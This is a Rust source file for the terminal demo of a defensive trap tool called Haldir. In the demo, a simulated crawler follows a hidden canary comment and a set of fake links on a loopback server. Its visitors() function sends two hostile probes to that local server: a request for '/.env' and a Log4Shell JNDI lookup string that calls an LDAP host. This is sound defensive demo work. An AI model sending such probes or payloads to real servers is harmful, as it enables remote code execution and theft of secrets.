use std::collections::{HashSet, VecDeque};
use std::pin::Pin;
use std::sync::atomic::Ordering;
use std::time::Duration;

use tokio::sync::Mutex;

use crate::error::CliError;
use crate::runtime_wiring::wait_for_shutdown_signal;

use super::apply::apply_poll;
use super::client::{http_get, now_unix_ms};
use super::demo::{
    DEFAULT_DEMO_STEPS, DEMO_AGENT_IP, DEMO_TIMEOUT, DemoOptions, DemoReport, DemoRig,
    extract_hidden_audit_trap, extract_href_paths, format_demo_summary,
};
use super::discovery::DiscoveredConfig;
use super::health::count;
use super::input::KeyOutcome;
use super::poller::poll_once;
use super::state::TuiState;
use super::teller::read_story;
use super::tui::{TerminalGuard, UI_TICK, drain_key_events, handle_export_snapshot, use_colors};
use super::window::EventWindow;
use super::write_frame;

const DEFAULT_DEMO_HOP_MS: u64 = 35;

/// The one shutdown listener of the session, shared by its loops so no signal is missed.
type Shutdown = Pin<Box<dyn Future<Output = ()> + Send>>;

/// Runs a real attacker against a real Haldir on the loopback interface and shows it on the normal
/// screens. They stay open for a look around or a replay until the user quits.
pub(crate) async fn run_demo_tui(opts: DemoOptions) -> Result<DemoReport, CliError> {
    let target_steps = if opts.steps == 0 { DEFAULT_DEMO_STEPS } else { opts.steps };
    let hop_ms = if opts.interval_ms == 1000 {
        DEFAULT_DEMO_HOP_MS
    } else {
        opts.interval_ms.clamp(10, 250)
    };
    let mut guard = TerminalGuard::enter()?;
    let mut shutdown: Shutdown = Box::pin(wait_for_shutdown_signal());
    let report = loop {
        let rig = tokio::select! {
            biased;
            () = shutdown.as_mut() => return Err(CliError::Sim("demo interrupted".to_owned())),
            rig = DemoRig::start() => rig?,
        };
        let metrics_url = format!("http://{}/metrics", rig.admin_addr);
        let mut session = Session::new(&rig, &metrics_url, target_steps);
        let result = session.run(&mut guard, &mut shutdown, hop_ms).await;
        rig.shutdown().await;
        let (report, replay) = result?;
        if !replay {
            break report;
        }
    };

    drop(guard);
    if !report.hidden_comment.is_empty() {
        let _ = write_frame(&format_demo_summary(
            &report.hidden_comment,
            report.requests_in,
            report.remaining_fake_links,
            report.upstream_hits,
        ));
    }
    Ok(report)
}

/// One run of the attacker, from the hidden link to the end.
struct Session<'a> {
    rig: &'a DemoRig,
    cfg: DiscoveredConfig,
    window: Mutex<EventWindow>,
    state: TuiState,
    target_steps: usize,
    pages: usize,
    frontier: VecDeque<String>,
    seen: HashSet<String>,
}

enum Next {
    GoOn,
    Quit,
    Replay,
}

impl<'a> Session<'a> {
    fn new(rig: &'a DemoRig, metrics_url: &str, target_steps: usize) -> Self {
        let mut state = TuiState::new_demo(metrics_url.to_owned(), now_unix_ms());
        state.color = use_colors();
        state.sqlite_label = Some("temporary, deleted at the end".to_owned());
        let cfg = DiscoveredConfig {
            metrics_url: metrics_url.to_owned(),
            sqlite_path: None,
            check_listen_addr: None,
            mode_label: "demo".to_owned(),
            config_source: None,
            ingest_secret_env: None,
            problem: None,
        };
        Self {
            rig,
            cfg,
            window: Mutex::default(),
            state,
            target_steps,
            pages: 0,
            frontier: VecDeque::new(),
            seen: HashSet::new(),
        }
    }

    /// Plays the attack and waits for the user. The flag says whether to play it again.
    async fn run(
        &mut self,
        guard: &mut TerminalGuard,
        shutdown: &mut Shutdown,
        hop_ms: u64,
    ) -> Result<(DemoReport, bool), CliError> {
        self.visitors().await;
        let docs = self.get("/docs").await?;
        let (hidden_comment, entry_trap_path) = extract_hidden_audit_trap(&docs)
            .ok_or_else(|| CliError::Sim("hidden HTML canary comment missing from /docs".to_owned()))?;
        self.seen.insert(entry_trap_path.clone());
        self.frontier.push_back(entry_trap_path.clone());
        let mut last_node_path = entry_trap_path.clone();
        self.refresh().await;
        guard.draw(&mut self.state)?;

        let mut next = Next::GoOn;
        while self.pages < self.target_steps && matches!(next, Next::GoOn) {
            if self.state.paused {
                next = self.wait(guard, shutdown, UI_TICK).await?;
                continue;
            }
            let Some(path) = self.frontier.pop_front() else { break };
            let page = self.get(&path).await?;
            self.pages += 1;
            for link in extract_href_paths(&page) {
                if self.seen.insert(link.clone()) {
                    self.frontier.push_back(link);
                }
            }
            last_node_path = path;
            if self.pages == 1 || self.pages.is_multiple_of(5) {
                self.refresh().await;
            }
            self.state.demo_line = Some(self.progress());
            guard.draw(&mut self.state)?;
            next = self.wait(guard, shutdown, Duration::from_millis(hop_ms)).await?;
        }

        self.state.demo_done = true;
        self.state.paused = false;
        self.refresh().await;
        guard.draw(&mut self.state)?;
        while matches!(next, Next::GoOn) {
            next = self.wait(guard, shutdown, UI_TICK).await?;
        }
        let report = DemoReport {
            requests_in: self.pages,
            remaining_fake_links: self.frontier.len(),
            llm_calls: self.state.llm_calls(),
            upstream_hits: self.rig.upstream_hits.load(Ordering::Relaxed),
            hidden_comment,
            entry_trap_path,
            last_node_path,
        };
        Ok((report, matches!(next, Next::Replay)))
    }

    async fn get(&self, path: &str) -> Result<String, CliError> {
        let hdr = [("X-Forwarded-For", DEMO_AGENT_IP)];
        let url = format!("http://{}{path}", self.rig.http_addr);
        let resp = http_get(&url, "text/html", &hdr, DEMO_TIMEOUT).await?;
        if resp.status != 200 {
            return Err(CliError::Sim(format!("demo GET {path} returned HTTP {}", resp.status)));
        }
        Ok(resp.body)
    }

    fn progress(&self) -> String {
        format!(
            "Demo: fake page {} of {} · {} links left · {} reached the site",
            self.pages,
            self.target_steps,
            self.frontier.len(),
            count(self.rig.upstream_hits.load(Ordering::Relaxed), "request", "requests"),
        )
    }

    /// Two more visitors, who look for something to break. Haldir answers them as well, whatever the
    /// status, so the demo goes on without them if it does not.
    async fn visitors(&self) {
        for (address, path) in [("203.0.113.9", "/.env"), ("2001:db8:77::5", "/?q=$%7Bjndi:ldap://203.0.113.1/x%7D")] {
            let url = format!("http://{}{path}", self.rig.http_addr);
            let _ = http_get(&url, "text/html", &[("X-Forwarded-For", address)], DEMO_TIMEOUT).await;
        }
    }

    async fn refresh(&mut self) {
        let result = poll_once(&self.cfg, Some(&self.rig.store), &self.window).await;
        if apply_poll(&mut self.state, result)
            && let Some(subject) = self.state.open_subject()
        {
            let told = read_story(Some(&self.rig.store), &subject).await;
            self.state.apply_story(&subject, told);
        }
        self.state.demo_line = Some(self.progress());
    }

    /// Answers keys for `time`, and longer than that only while a frame is drawn.
    async fn wait(
        &mut self,
        guard: &mut TerminalGuard,
        shutdown: &mut Shutdown,
        time: Duration,
    ) -> Result<Next, CliError> {
        tokio::select! {
            () = tokio::time::sleep(time) => {}
            () = shutdown.as_mut() => return Ok(Next::Quit),
        }
        let ticked = self.state.tick(now_unix_ms());
        let (outcome, any_input) = drain_key_events(&mut self.state);
        match outcome {
            KeyOutcome::Quit => return Ok(Next::Quit),
            KeyOutcome::ReplayDemo => return Ok(Next::Replay),
            KeyOutcome::ExportSnapshot => handle_export_snapshot(&mut self.state),
            KeyOutcome::ReadStory(subject) => {
                let told = read_story(Some(&self.rig.store), &subject).await;
                self.state.apply_story(&subject, told);
            }
            _ => {}
        }
        if ticked || any_input {
            guard.draw(&mut self.state)?;
        }
        Ok(Next::GoOn)
    }
}
